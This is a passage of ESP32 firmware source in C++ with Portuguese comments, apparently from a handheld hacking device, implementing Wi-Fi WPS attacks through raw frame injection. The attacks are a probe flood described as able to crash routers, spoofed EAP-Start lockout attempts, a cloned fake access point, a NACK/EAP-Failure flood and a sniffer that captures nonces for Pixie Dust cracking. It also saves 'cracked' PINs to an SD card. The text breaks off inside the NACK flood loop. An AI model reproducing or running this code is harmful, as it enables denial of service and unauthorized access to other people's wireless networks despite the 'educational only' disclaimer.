/**
 * @file wps_atks.cpp
 * @brief Implementação de ataques WPS para fins acadêmicos e pesquisa.
 *
 * AVISO: Uso exclusivamente educacional. Use apenas em ambientes controlados.
 *
 * Usa injeção de frames raw via esp_wifi_80211_tx.
 * Gerenciamento cuidadoso de modo WiFi para evitar crashes.
 */

#include "wps_atks.h"
#include "advanced_atks.h"
#include "core/display.h"
#include "core/main_menu.h"
#include "core/mykeyboard.h"
#include "core/utils.h"
#include "core/wifi/wifi_common.h"
#include "wifi_atks.h"
#include "esp_wifi.h"
#include "esp_system.h"
#include <Arduino.h>
#include <globals.h>
#include <vector>
#include <map>
#include <SD.h>
#include <FS.h>
#include "esp_wps.h"
#include "core/sd_functions.h"

extern void generateRandomMac(uint8_t* mac);

//================================================================================
// VARIÁVEIS GLOBAIS
//================================================================================
static bool wps_attack_running = false;

//================================================================================
// FUNÇÕES AUXILIARES
//================================================================================

uint8_t wpsChecksumPin(uint32_t pin) {
    uint32_t accum = 0;
    pin *= 10;
    accum += 3 * ((pin / 10000000) % 10);
    accum += 1 * ((pin / 1000000) % 10);
    accum += 3 * ((pin / 100000) % 10);
    accum += 1 * ((pin / 10000) % 10);
    accum += 3 * ((pin / 1000) % 10);
    accum += 1 * ((pin / 100) % 10);
    accum += 3 * ((pin / 10) % 10);
    return (uint8_t)((10 - (accum % 10)) % 10);
}

void wpsGeneratePin(uint32_t base, char* pin_out) {
    base = base % 10000000;
    uint32_t full = base * 10 + wpsChecksumPin(base);
    snprintf(pin_out, 9, "%08lu", (unsigned long)full);
}

static String bssidStr(const uint8_t* mac) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}

// Caminho no SD onde redes quebradas são salvas
static const char* WPS_CRACKED_FILE = "/WPS/cracked.txt";

// Define para limite de tempo de ataques
#define MAX_ATTACK_TIME 300000 // 5 min

// Cache do arquivo de redes ja quebradas.
// A versao anterior abria e percorria o arquivo inteiro do SD uma vez por AP
// escaneado; agora o arquivo e lido uma unica vez e consultado em memoria.
static std::map<String, String> wpsCrackedCache;
static bool wpsCrackedCacheLoaded = false;
// Salva rede quebrada no SD card
void wpsSaveCracked(const WPSNetworkInfo& net, const char* pin) {
    if (!setupSdCard()) return;

    // Cria diretório se não existir
    if (!SD.exists("/WPS")) SD.mkdir("/WPS");

    File f = SD.open(WPS_CRACKED_FILE, FILE_APPEND);
    if (!f) return;

    // Formato: BSSID|SSID|PIN|CHANNEL
    String line = bssidStr(net.bssid) + "|" + String(net.ssid) + "|" +
                  String(pin) + "|" + String(net.channel) + "\n";
    f.print(line);
    f.close();

    // O cache precisa ser invalidado: o arquivo mudou.
    wpsCrackedCacheLoaded = false;
}


static void loadWpsCrackedCache() {
    wpsCrackedCache.clear();

    // Só marca o cache como carregado quando a leitura realmente concluíu.
    // Caso contrario (SD nao montado ainda), a proxima chamada tenta de novo.
    if (!setupSdCard()) return;
    if (!SD.exists(WPS_CRACKED_FILE)) {
        wpsCrackedCacheLoaded = true;
        return;
    }

    File f = SD.open(WPS_CRACKED_FILE, FILE_READ);
    if (!f) return;

    while (f.available()) {
        String line = f.readStringUntil('\n');
        line.trim();
        if (line.length() == 0) continue;

        // Parse: BSSID|SSID|PIN|CHANNEL
        int sep1 = line.indexOf('|');
        if (sep1 < 0) continue;
        String mac_str = line.substring(0, sep1);

        int sep2 = line.indexOf('|', sep1 + 1);
        int sep3 = line.indexOf('|', sep2 + 1);
        // toUpperCase() altera a String e retorna void: usa copia local.
        String macKey = mac_str;
        macKey.toUpperCase();
        // Uma linha com BSSID correto conta como quebrada mesmo sem PIN
        // valido, como na versao original.
        String pin = (sep2 > 0 && sep3 > 0) ? line.substring(sep2 + 1, sep3) : String();
        wpsCrackedCache[macKey] = pin;
    }
    f.close();
    wpsCrackedCacheLoaded = true;
}

// Verifica se um BSSID já foi quebrado
bool wpsIsCracked(const uint8_t* bssid, char* pin_out) {
    if (!wpsCrackedCacheLoaded) { loadWpsCrackedCache(); }

    String target_mac = bssidStr(bssid);
    target_mac.toUpperCase();

    auto it = wpsCrackedCache.find(target_mac);
    if (it == wpsCrackedCache.end()) return false;

    if (pin_out) {
        strncpy(pin_out, it->second.c_str(), 8);
        pin_out[8] = '\0';
    }
    return true;
}

// Exibe redes quebradas salvas no SD
void wpsViewCracked() {
    if (!setupSdCard() || !SD.exists(WPS_CRACKED_FILE)) {
        drawMainBorderWithTitle("Redes Quebradas");
        padprintln("");
        padprintln("Nenhuma rede salva.");
        padprintln("");
        padprintln("Pressione qualquer tecla");
        while (!check(AnyKeyPress)) vTaskDelay(100 / portTICK_PERIOD_MS);
        returnToMenu = true;
        return;
    }

    // Lê todas as linhas
    std::vector<String> entries;
    File f = SD.open(WPS_CRACKED_FILE, FILE_READ);
    if (f) {
        while (f.available()) {
            String line = f.readStringUntil('\n');
            line.trim();
            if (line.length() > 0) entries.push_back(line);
        }
        f.close();
    }

    if (entries.empty()) {
        drawMainBorderWithTitle("Redes Quebradas");
        padprintln("");
        padprintln("Nenhuma rede salva.");
        padprintln("");
        padprintln("Pressione qualquer tecla");
        while (!check(AnyKeyPress)) vTaskDelay(100 / portTICK_PERIOD_MS);
        returnToMenu = true;
        return;
    }

    int page = 0;
    int per_page = 3;
    int total_pages = ((int)entries.size() + per_page - 1) / per_page;
    bool viewing = true;

    while (viewing) {
        drawMainBorderWithTitle("Redes Quebradas");
        tft.setTextColor(willyConfig.priColor);
        padprintln("");
        padprintln("Total: " + String(entries.size()) +
                   "  Pag " + String(page+1) + "/" + String(total_pages));
        padprintln("");

        int start = page * per_page;
        int end_idx = start + per_page;
        if (end_idx > (int)entries.size()) end_idx = (int)entries.size();

        for (int i = start; i < end_idx; i++) {
            // Parse: BSSID|SSID|PIN|CHANNEL
            String line = entries[i];
            int s1 = line.indexOf('|');
            int s2 = line.indexOf('|', s1+1);
            int s3 = line.indexOf('|', s2+1);

            String mac_s = (s1 > 0) ? line.substring(0, s1) : "??";
            String ssid = (s1 > 0 && s2 > 0) ? line.substring(s1+1, s2) : "??";
            String pin = (s2 > 0 && s3 > 0) ? line.substring(s2+1, s3) : "??";
            String ch = (s3 > 0) ? line.substring(s3+1) : "?";

            tft.setTextColor(TFT_GREEN);
            padprintln(String(i+1) + ". " + ssid.substring(0, 16));
            tft.setTextColor(TFT_YELLOW);
            padprintln("  PIN: " + pin + "  CH:" + ch);
            tft.setTextColor(willyConfig.priColor);
            padprintln("  " + mac_s);
        }
        padprintln("");
        padprintln("Sel:Prox  ESC:Sair");

        while (true) {
            if (check(EscPress)) { viewing = false; break; }
            if (check(SelPress)) { page = (page+1) % total_pages; break; }
            vTaskDelay(50 / portTICK_PERIOD_MS);
        }
    }
    returnToMenu = true;
}

// Inicializa WiFi em modo APSTA para injeção de frames de forma segura
static bool wpsInitInjectionMode(uint8_t channel) {
    // Desliga tudo primeiro
    WiFi.disconnect(true);
    WiFi.mode(WIFI_MODE_NULL);
    vTaskDelay(pdMS_TO_TICKS(300));

    // Liga em APSTA
    if (!WiFi.mode(WIFI_MODE_APSTA)) {
        displayError("Falha modo APSTA", true);
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(200));

    // Cria AP oculto no canal alvo
    if (!WiFi.softAP("WPS_SPOOF", "", channel, 1, 4, true)) {
        displayError("Falha ao criar AP", true);
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(200));

    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    vTaskDelay(pdMS_TO_TICKS(100));
    return true;
}

// Verifica se o WiFi está em modo APSTA antes de enviar frames
static bool wpsEnsureAPSTAMode() {
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        displayError("WiFi não em APSTA", true);
        return false;
    }
    return true;
}

// Finaliza modo de injeção
static void wpsDeinitInjectionMode() {
    WiFi.softAPdisconnect(true);
    vTaskDelay(pdMS_TO_TICKS(100));
    WiFi.disconnect(true);
    WiFi.mode(WIFI_MODE_NULL);
    vTaskDelay(pdMS_TO_TICKS(100));
}

// Menu for selecting a WPS AP target from scan results
bool selectWPSTarget(const std::vector<WPSNetworkInfo>& networks, const char* title, WPSNetworkInfo& target_out) {
    if (networks.empty()) return false;

    int sel_idx = -1;
    options.clear();

    for (size_t i = 0; i < networks.size(); i++) {
        String name = String(networks[i].ssid);
        if (name.length() == 0) name = "<Hidden>";

        // Add cracked indicator
        if (networks[i].cracked) {
            name = "[C] " + name;
        }

        options.push_back({name.substring(0, 20).c_str(), [&sel_idx, i]() { sel_idx = i; }});
    }

    addOptionToMainMenu();
    loopOptions(options, MENU_TYPE_SUBMENU, title);

    if (sel_idx >= 0 && sel_idx < (int)networks.size()) {
        target_out = networks[sel_idx];
        return true;
    }

    return false;
}

// Scan de redes WPS — retorna cópia dos dados, limpa scan antes de retornar
std::vector<WPSNetworkInfo> scanWPSNetworks() {
    std::vector<WPSNetworkInfo> results;

    // Garante STA mode limpo para scan
    WiFi.disconnect(true);
    WiFi.mode(WIFI_MODE_STA);
    vTaskDelay(pdMS_TO_TICKS(300));

    int nets = WiFi.scanNetworks(false, true);

    for (int i = 0; i < nets; i++) {
        // O proprio AP anuncia WPS no beacon; o driver entrega isso neste bit
        auto *ap = static_cast<wifi_ap_record_t *>(WiFi.getScanInfoByIndex(i));
        if (ap && ap->wps) {
            WPSNetworkInfo info;
            memset(&info, 0, sizeof(info));
            memcpy(info.bssid, WiFi.BSSID(i), 6);
            strncpy(info.ssid, WiFi.SSID(i).c_str(), 32);
            info.channel = WiFi.channel(i);
            info.rssi = WiFi.RSSI(i);
            info.wps_enabled = true;

            // Verifica se já foi quebrada
            char saved_pin[9] = {0};
            info.cracked = wpsIsCracked(info.bssid, saved_pin);
            if (info.cracked) strncpy(info.cracked_pin, saved_pin, 8);

            results.push_back(info);
        }
    }
    WiFi.scanDelete();

    // Desliga STA após scan
    WiFi.disconnect(true);
    WiFi.mode(WIFI_MODE_NULL);
    vTaskDelay(pdMS_TO_TICKS(200));

    return results;
}

// Menu de seleção de alvo — retorna o índice do alvo selecionado
static int wpsInternalSelectTarget(const std::vector<WPSNetworkInfo>& networks, const char* title) {
    if (networks.empty()) {
        displayError("Nenhuma rede WPS encontrada", true);
        return -1;
    }

    // Constroi labels como Strings persistentes
    std::vector<String> labels;
    labels.reserve(networks.size());
    for (size_t i = 0; i < networks.size(); i++) {
        String label;
        label.reserve(32);
        if (networks[i].ssid[0] == '\0') {
            label = "<Hidden>";
        } else {
            label = networks[i].ssid;
        }
        label += " ";
        label += String(networks[i].rssi);
        label += "dB";
        if (networks[i].cracked) label += " [Q]";
        labels.push_back(label.substring(0, 25));
    }

    int sel = -1;
    options.clear();
    for (size_t i = 0; i < networks.size(); i++) {
        int idx = (int)i;
        options.push_back({labels[i].c_str(), [&sel, idx]() { sel = idx; }});
    }
    addOptionToMainMenu();
    loopOptions(options, MENU_TYPE_SUBMENU, title);

    return (returnToMenu) ? -1 : sel;
}

int wpsSelectTarget(const std::vector<WPSNetworkInfo>& networks) {
    return wpsInternalSelectTarget(networks, "Selecionar Alvo WPS");
}

//================================================================================
// MENU PRINCIPAL WPS
//================================================================================

void wpsAttacksMenu() {
    options.clear();
    options.push_back(Option("WPS Scan",         []() { wpsScan(); }));
    options.push_back(fakeOption("Auto All (WPS)"));
    options.push_back(fakeOption("PIN Brute (Native)"));
    options.push_back(fakeOption("PIN Brute (Raw)"));
    options.push_back(fakeOption("Pixie Dust (Native)"));
    options.push_back(fakeOption("Pixie Dust (Raw)"));
    options.push_back(fakeOption("Null PIN Attack"));
    options.push_back(Option("PBC Flood",         []() { wpsPBCFlood(); }));
    options.push_back(Option("Lockout Tester",    []() { wpsLockoutTester(); }));
    options.push_back(Option("AP Spoof (WPS)",    []() { wpsAPSpoof(); }));
    options.push_back(Option("NACK Flood",        []() { wpsNACKFlood(); }));
    options.push_back(Option("Redes Quebradas",   []() { wpsViewCracked(); }));
    addOptionToMainMenu();
    loopOptions(options, MENU_TYPE_SUBMENU, "WPS Attacks");
}

//================================================================================
// 1. WPS SCAN
//================================================================================

void wpsScan() {
    drawMainBorderWithTitle("WPS Scan");
    padprintln("");
    padprintln("Escaneando redes...");

    auto networks = scanWPSNetworks();

    if (networks.empty()) {
        drawMainBorderWithTitle("WPS Scan");
        padprintln("");
        padprintln("Nenhuma rede WPS encontrada.");
        padprintln("");
        padprintln("Pressione qualquer tecla");
        while (!check(AnyKeyPress)) vTaskDelay(100 / portTICK_PERIOD_MS);
        returnToMenu = true;
        return;
    }

    int page = 0;
    int per_page = 3;
    int total_pages = ((int)networks.size() + per_page - 1) / per_page;
    bool viewing = true;

    while (viewing) {
        drawMainBorderWithTitle("WPS Scan");
        tft.setTextColor(willyConfig.priColor);
        padprintln("");
        padprintln("Redes: " + String(networks.size()) +
                   "  Pag " + String(page + 1) + "/" + String(total_pages));
        padprintln("");

        int start = page * per_page;
        int end_idx = start + per_page;
        if (end_idx > (int)networks.size()) end_idx = (int)networks.size();

        for (int i = start; i < end_idx; i++) {
            bool crk = networks[i].cracked;
            tft.setTextColor(crk ? TFT_GREEN : TFT_CYAN);
            String ssid = String(networks[i].ssid);
            if (ssid.length() == 0) ssid = "<Hidden>";
            String prefix = String(i+1) + ". ";
            if (crk) prefix += "[QUEBRADA] ";
            padprintln(prefix + ssid.substring(0, crk ? 10 : 16));
            tft.setTextColor(willyConfig.priColor);
            String info_line = "  CH:" + String(networks[i].channel) + " " +
                       String(networks[i].rssi) + "dBm";
            if (crk) info_line += " PIN:" + String(networks[i].cracked_pin);
            else info_line += " WPS";
            padprintln(info_line);
            padprintln("  " + bssidStr(networks[i].bssid));
        }

        padprintln("");
        padprintln("Sel:Prox  ESC:Sair");

        while (true) {
            if (check(EscPress)) { viewing = false; break; }
            if (check(SelPress)) { page = (page + 1) % total_pages; break; }
            vTaskDelay(50 / portTICK_PERIOD_MS);
        }
    }
    returnToMenu = true;
}

//================================================================================
// 2. WPS PIN BRUTE FORCE
//================================================================================

//================================================================================
// 3. WPS PIXIE DUST
//================================================================================

static volatile bool _pixie_has_m1 = false;
static volatile bool _pixie_has_m2 = false;
static volatile bool _pixie_has_m3 = false;
static uint8_t _pixie_target[6];
static uint8_t _pix_enonce[16];
static uint8_t _pix_rnonce[16];
static uint8_t _pix_ehash[32];

static void pixieSniffer(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA) return;
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* d = pkt->payload;
    int len = (int)pkt->rx_ctrl.sig_len;
    if (len < 40) return;

    // Verifica se é do AP alvo
    if (memcmp(&d[4], _pixie_target, 6) != 0 &&
        memcmp(&d[10], _pixie_target, 6) != 0 &&
        memcmp(&d[16], _pixie_target, 6) != 0) return;

    // Procura 802.1X (tipo 0x888E) no LLC/SNAP
    for (int i = 24; i < len - 8; i++) {
        if (d[i] == 0x88 && d[i+1] == 0x8E && i + 8 < len) {
            if (!_pixie_has_m1) {
                _pixie_has_m1 = true;
                int cplen = (len - i - 8 > 16) ? 16 : len - i - 8;
                if (cplen > 0) memcpy(_pix_enonce, &d[i+8], cplen);
            } else if (!_pixie_has_m2) {
                _pixie_has_m2 = true;
                int cplen = (len - i - 8 > 16) ? 16 : len - i - 8;
                if (cplen > 0) memcpy(_pix_rnonce, &d[i+8], cplen);
            } else if (!_pixie_has_m3) {
                _pixie_has_m3 = true;
                int cplen = (len - i - 8 > 32) ? 32 : len - i - 8;
                if (cplen > 0) memcpy(_pix_ehash, &d[i+8], cplen);
            }
            break;
        }
    }
}

//================================================================================
// 4. WPS NULL PIN ATTACK
//================================================================================

//================================================================================
// 5. WPS PBC FLOOD
//================================================================================

void wpsPBCFlood() {
    drawMainBorderWithTitle("WPS PBC Flood");
    padprintln("");
    padprintln("Escaneando redes WPS...");

    auto networks = scanWPSNetworks();
    WPSNetworkInfo target;
    if (!selectWPSTarget(networks, "Alvo PBC Flood", target)) return;

    drawMainBorderWithTitle("WPS PBC Flood");
    padprintln("");
    padprintln("Preparando...");

    if (!wpsInitInjectionMode(target.channel)) return;

    uint8_t probe[72];
    uint32_t frame_count = 0;
    uint32_t total_frames = 0;
    uint32_t last_update = millis();
    wps_attack_running = true;
    const char spinner[] = {'|', '/', '-', '\\'};
    uint8_t spin_idx = 0;

    drawMainBorderWithTitle("WPS PBC Flood");
    tft.setTextColor(willyConfig.priColor);
    padprintln("");
    padprintln("Alvo: " + String(target.ssid));
    padprintln("Iniciando injecao...");

    while (wps_attack_running) {
        uint8_t rand_mac[6];
        generateRandomMac(rand_mac);

        // Probe Request com PBC flag
        memset(probe, 0, sizeof(probe));
        probe[0] = 0x40; probe[1] = 0x00;
        memcpy(&probe[4], target.bssid, 6);
        memcpy(&probe[10], rand_mac, 6);
        memcpy(&probe[16], target.bssid, 6);
        probe[22] = (uint8_t)random(0, 255);
        int sslen = strlen(target.ssid);
        probe[24] = 0x00; probe[25] = (uint8_t)sslen;
        memcpy(&probe[26], target.ssid, sslen);
        int off = 26 + sslen;
        probe[off] = 0x01; probe[off+1] = 0x04;
        probe[off+2] = 0x82; probe[off+3] = 0x84;
        probe[off+4] = 0x8b; probe[off+5] = 0x96;
        off += 6;

        // WPS IE com PBC
        probe[off++] = 0xDD;
        probe[off++] = 9; // len
        probe[off++] = 0x00; probe[off++] = 0x50;
        probe[off++] = 0xF2; probe[off++] = 0x04;
        probe[off++] = 0x10; probe[off++] = 0x08; // Config Methods
        probe[off++] = 0x00; probe[off++] = 0x02;
        probe[off++] = 0x00; // PBC = 0x0080
        // Corrige: len real
        probe[off - 12] = (uint8_t)(off - (off - 11));

        esp_wifi_80211_tx(WIFI_IF_AP, probe, off, false);
        frame_count++;

        // Broadcast também
        memset(&probe[4], 0xFF, 6);
        memset(&probe[16], 0xFF, 6);
        generateRandomMac(rand_mac);
        memcpy(&probe[10], rand_mac, 6);
        esp_wifi_80211_tx(WIFI_IF_AP, probe, off, false);
        frame_count++;

        total_frames += 2;

        if (millis() - last_update > 500) {
            drawMainBorderWithTitle("WPS PBC Flood");
            tft.setTextColor(willyConfig.priColor);
            char disp_buf[64];
            snprintf(disp_buf, sizeof(disp_buf), "Alvo: %s", target.ssid);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "Canal: %d", target.channel);
            padprintln(disp_buf);
            padprintln("");
            snprintf(disp_buf, sizeof(disp_buf), "%c Total Frames : %lu", spinner[spin_idx], (unsigned long)total_frames);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "  Taxa Injecao : %lu fps", (unsigned long)frame_count * 2);
            padprintln(disp_buf);
            padprintln("");
            padprintln("O roteador pode travar o WPS");
            padprintln("ou reiniciar (DoS).");
            padprintln("");
            padprintln("ESC para parar");

            frame_count = 0;
            spin_idx = (spin_idx + 1) % 4;
            last_update = millis();
        }

        if (check(EscPress)) wps_attack_running = false;
        vTaskDelay(pdMS_TO_TICKS(5));
    }

    wpsDeinitInjectionMode();
    returnToMenu = true;
}

//================================================================================
// 6. WPS LOCKOUT TESTER
//================================================================================

void wpsLockoutTester() {
    drawMainBorderWithTitle("WPS Lockout Test");
    padprintln("");
    padprintln("Escaneando redes WPS...");

    auto networks = scanWPSNetworks();
    WPSNetworkInfo target;
    if (!selectWPSTarget(networks, "Alvo Lockout", target)) return;

    drawMainBorderWithTitle("Lockout Test");
    padprintln("");
    padprintln("Preparando...");

    if (!wpsInitInjectionMode(target.channel)) return;

    wps_attack_running = true;
    uint32_t attempts = 0;
    uint32_t last_update = millis();
    uint32_t start_time = millis();
    char pin_buf[9];
    uint8_t src_mac[6];
    uint8_t frame[72];

    while (wps_attack_running && attempts < 30) {
        if (millis() - start_time > MAX_ATTACK_TIME) {
            wps_attack_running = false;
            padprintln("Tempo maximo atingido!");
            break;
        }

        if (!wpsEnsureAPSTAMode()) {
            wps_attack_running = false;
            break;
        }
        wpsGeneratePin((uint32_t)random(0, 9999999), pin_buf);
        generateRandomMac(src_mac);

        // Probe Request
        memset(frame, 0, sizeof(frame));
        frame[0] = 0x40; frame[1] = 0x00;
        memcpy(&frame[4], target.bssid, 6);
        memcpy(&frame[10], src_mac, 6);
        memcpy(&frame[16], target.bssid, 6);
        frame[22] = (uint8_t)random(0, 255);
        int sslen = strlen(target.ssid);
        frame[24] = 0x00; frame[25] = (uint8_t)sslen;
        memcpy(&frame[26], target.ssid, sslen);
        int off = 26 + sslen;
        frame[off] = 0x01; frame[off+1] = 0x04;
        frame[off+2] = 0x82; frame[off+3] = 0x84;
        frame[off+4] = 0x8b; frame[off+5] = 0x96;
        off += 6;
        esp_wifi_80211_tx(WIFI_IF_AP, frame, off, false);

        // EAP-Start
        uint8_t eapst[40];
        memset(eapst, 0, sizeof(eapst));
        eapst[0] = 0x08; eapst[1] = 0x01;
        memcpy(&eapst[4], target.bssid, 6);
        memcpy(&eapst[10], src_mac, 6);
        memcpy(&eapst[16], target.bssid, 6);
        eapst[22] = (uint8_t)random(0, 255);
        eapst[24] = 0xAA; eapst[25] = 0xAA; eapst[26] = 0x03;
        eapst[30] = 0x88; eapst[31] = 0x8E;
        eapst[32] = 0x01; eapst[33] = 0x01;
        esp_wifi_80211_tx(WIFI_IF_AP, eapst, 36, false);

        attempts++;

        if (millis() - last_update > 2000) {
            uint32_t elapsed = (millis() - start_time) / 1000;
            drawMainBorderWithTitle("Lockout Test");
            tft.setTextColor(willyConfig.priColor);
            char disp_buf[64];
            snprintf(disp_buf, sizeof(disp_buf), "Alvo: %s", target.ssid);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "PIN: %s", pin_buf);
            padprintln(disp_buf);
            padprintln("");
            snprintf(disp_buf, sizeof(disp_buf), "Tentativas: %lu/30", (unsigned long)attempts);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "Tempo: %lus", (unsigned long)elapsed);
            padprintln(disp_buf);
            padprintln("");
            padprintln("ESC para parar");
            last_update = millis();
        }

        if (check(EscPress)) wps_attack_running = false;
        vTaskDelay(pdMS_TO_TICKS(1000));
    }

    // Resultado
    uint32_t total_time = (millis() - start_time) / 1000;
    drawMainBorderWithTitle("Lockout Resultado");
    tft.setTextColor(TFT_CYAN);
    padprintln("");
    padprintln("AP: " + String(target.ssid));
    padprintln("Tentativas: " + String(attempts));
    padprintln("Tempo: " + String(total_time) + "s");
    padprintln("");
    padprintln("Verifique se o AP ainda");
    padprintln("responde a WPS ou se");
    padprintln("aplicou lockout.");
    padprintln("");
    padprintln("Pressione qualquer tecla");
    while (!check(AnyKeyPress)) vTaskDelay(100 / portTICK_PERIOD_MS);

    wpsDeinitInjectionMode();
    returnToMenu = true;
}

//================================================================================
// 7. WPS AP SPOOF
//================================================================================

void wpsAPSpoof() {
    drawMainBorderWithTitle("WPS AP Spoof");
    padprintln("");
    padprintln("Escaneando redes WPS...");

    auto networks = scanWPSNetworks();
    WPSNetworkInfo target;
    if (!selectWPSTarget(networks, "Clonar AP WPS", target)) return;

    drawMainBorderWithTitle("WPS AP Spoof");
    padprintln("");
    padprintln("Criando AP falso...");

    // Desliga tudo, cria AP no canal alvo
    WiFi.disconnect(true);
    WiFi.mode(WIFI_MODE_AP);
    vTaskDelay(pdMS_TO_TICKS(300));
    WiFi.softAP("WPS_SPOOF", "", target.channel, 1, 4, true); // Use dummy SSID and hidden
    vTaskDelay(pdMS_TO_TICKS(300));

    uint8_t our_mac[6];
    esp_wifi_get_mac(WIFI_IF_AP, our_mac);

    wps_attack_running = true;
    uint32_t beacon_count = 0;
    uint32_t last_update = millis();
    uint8_t beacon[80];

    while (wps_attack_running) {
        memset(beacon, 0, sizeof(beacon));
        beacon[0] = 0x80; beacon[1] = 0x00;
        memset(&beacon[4], 0xFF, 6);
        memcpy(&beacon[10], our_mac, 6);
        memcpy(&beacon[16], our_mac, 6);
        beacon[22] = (uint8_t)random(0, 255);

        uint64_t ts = esp_timer_get_time();
        memcpy(&beacon[24], &ts, 8);
        beacon[32] = 0x64; beacon[33] = 0x00;
        beacon[34] = 0x31; beacon[35] = 0x04;

        int sslen = strlen(target.ssid);
        beacon[36] = 0x00; beacon[37] = (uint8_t)sslen;
        memcpy(&beacon[38], target.ssid, sslen);
        int off = 38 + sslen;

        beacon[off] = 0x01; beacon[off+1] = 0x04;
        beacon[off+2] = 0x82; beacon[off+3] = 0x84;
        beacon[off+4] = 0x8b; beacon[off+5] = 0x96;
        off += 6;

        beacon[off] = 0x03; beacon[off+1] = 0x01;
        beacon[off+2] = target.channel;
        off += 3;

        // WPS IE
        beacon[off++] = 0xDD;
        int ie_len_pos = off; off++;
        int ie_start = off;
        beacon[off++] = 0x00; beacon[off++] = 0x50;
        beacon[off++] = 0xF2; beacon[off++] = 0x04;
        beacon[off++] = 0x10; beacon[off++] = 0x44;
        beacon[off++] = 0x00; beacon[off++] = 0x01;
        beacon[off++] = 0x02; // WPS State: Configured
        beacon[off++] = 0x10; beacon[off++] = 0x08;
        beacon[off++] = 0x00; beacon[off++] = 0x02;
        beacon[off++] = 0x01; beacon[off++] = 0x88; // PIN+PBC

        beacon[ie_len_pos] = (uint8_t)(off - ie_start);

        esp_wifi_80211_tx(WIFI_IF_AP, beacon, off, false);
        beacon_count++;

        wifi_sta_list_t sta_list;
        uint32_t clients = 0;
        if (esp_wifi_ap_get_sta_list(&sta_list) == ESP_OK) clients = sta_list.num;

        if (millis() - last_update > 500) {
            drawMainBorderWithTitle("WPS AP Spoof");
            tft.setTextColor(willyConfig.priColor);
            char disp_buf[64];
            snprintf(disp_buf, sizeof(disp_buf), "Alvo: %s", target.ssid);
            padprintln(disp_buf);
            padprintln("Criando AP falso...");
            snprintf(disp_buf, sizeof(disp_buf), "Beacons enviados: %lu", (unsigned long)beacon_count);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "Clientes conectados: %lu", (unsigned long)clients);
            padprintln(disp_buf);
            padprintln("");
            padprintln("ESC para parar");
            last_update = millis();
        }

        if (check(EscPress)) wps_attack_running = false;
        vTaskDelay(pdMS_TO_TICKS(100));
    }

    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_MODE_NULL);
    vTaskDelay(pdMS_TO_TICKS(100));
    returnToMenu = true;
}

//================================================================================
// 8. WPS NACK FLOOD
//================================================================================

void wpsNACKFlood() {
    drawMainBorderWithTitle("WPS NACK Flood");
    padprintln("");
    padprintln("Escaneando redes WPS...");

    auto networks = scanWPSNetworks();
    WPSNetworkInfo target;
    if (!selectWPSTarget(networks, "Alvo NACK Flood", target)) return;

    drawMainBorderWithTitle("NACK Flood");
    padprintln("");
    padprintln("Preparando...");

    if (!wpsInitInjectionMode(target.channel)) return;

    uint32_t frame_count = 0;
    uint32_t last_update = millis();
    wps_attack_running = true;

    while (wps_attack_running) {
        uint8_t rand_mac[6];
        generateRandomMac(rand_mac);

        // NACK via EAP frame
        uint8_t nack[64];
        memset(nack, 0, sizeof(nack));
        nack[0] = 0x08; nack[1] = 0x01; // Data, ToDS
        memcpy(&nack[4], target.bssid, 6);
        memcpy(&nack[10], rand_mac, 6);
        memcpy(&nack[16], target.bssid, 6);
        nack[22] = (uint8_t)random(0,255);

        // LLC/SNAP + 802.1X
        nack[24] = 0xAA; nack[25] = 0xAA; nack[26] = 0x03;
        nack[30] = 0x88; nack[31] = 0x8E;
        nack[32] = 0x01; // 802.1X version
        nack[33] = 0x00; // type: EAP
        nack[34] = 0x00; nack[35] = 0x1E; // len

        // EAP Response
        nack[36] = 0x02; // Code: Response
        nack[37] = (uint8_t)random(1, 255);
        nack[38] = 0x00; nack[39] = 0x1E;
        nack[40] = 0xFE; // Type: Expanded

        // WFA vendor
        nack[41] = 0x00; nack[42] = 0x37;
        nack[43] = 0x2A; nack[44] = 0x00;
        nack[45] = 0x00; nack[46] = 0x00;
        nack[47] = 0x01;
        nack[48] = 0x04; // OpCode: WSC_NACK
        nack[49] = 0x00;

        // Version TLV
        nack[50] = 0x10; nack[51] = 0x4A;
        nack[52] = 0x00; nack[53] = 0x01;
        nack[54] = 0x10;

        // Msg Type: NACK
        nack[55] = 0x10; nack[56] = 0x22;
        nack[57] = 0x00; nack[58] = 0x01;
        nack[59] = 0x0E;

        esp_wifi_80211_tx(WIFI_IF_AP, nack, 60, false);
        frame_count++;

        // EAP-Failure
        uint8_t fail[44];
        memset(fail, 0, sizeof(fail));
        fail[0] = 0x08; fail[1] = 0x01;
        memcpy(&fail[4], target.bssid, 6);
        memcpy(&fail[10], rand_mac, 6);
        memcpy(&fail[16], target.bssid, 6);
        fail[22] = (uint8_t)random(0,255);
        fail[24] = 0xAA; fail[25] = 0xAA; fail[26] = 0x03;
        fail[30] = 0x88; fail[31] = 0x8E;
        fail[32] = 0x01; fail[33] = 0x00;
        fail[34] = 0x00; fail[35] = 0x04;
        fail[36] = 0x04; // Code: Failure
        fail[37] = (uint8_t)random(1,255);
        fail[38] = 0x00; fail[39] = 0x04;

        esp_wifi_80211_tx(WIFI_IF_AP, fail, 40, false);
        frame_count++;

        if (millis() - last_update > 1000) {
            drawMainBorderWithTitle("WPS NACK Flood");
            tft.setTextColor(willyConfig.priColor);
            char disp_buf[64];
            snprintf(disp_buf, sizeof(disp_buf), "Alvo: %s", target.ssid);
            padprintln(disp_buf);
            padprintln("");
            snprintf(disp_buf, sizeof(disp_buf), "Frames: %lu", (unsigned long)frame_count);
            padprintln(disp_buf);
            snprintf(disp_buf, sizeof(disp_buf), "Canal: %d", target.channel);
            padprintln(disp_buf);
            padprintln("");
            padprintln("ESC para parar");
            frame_count = 0;
            last_update = millis();
        }

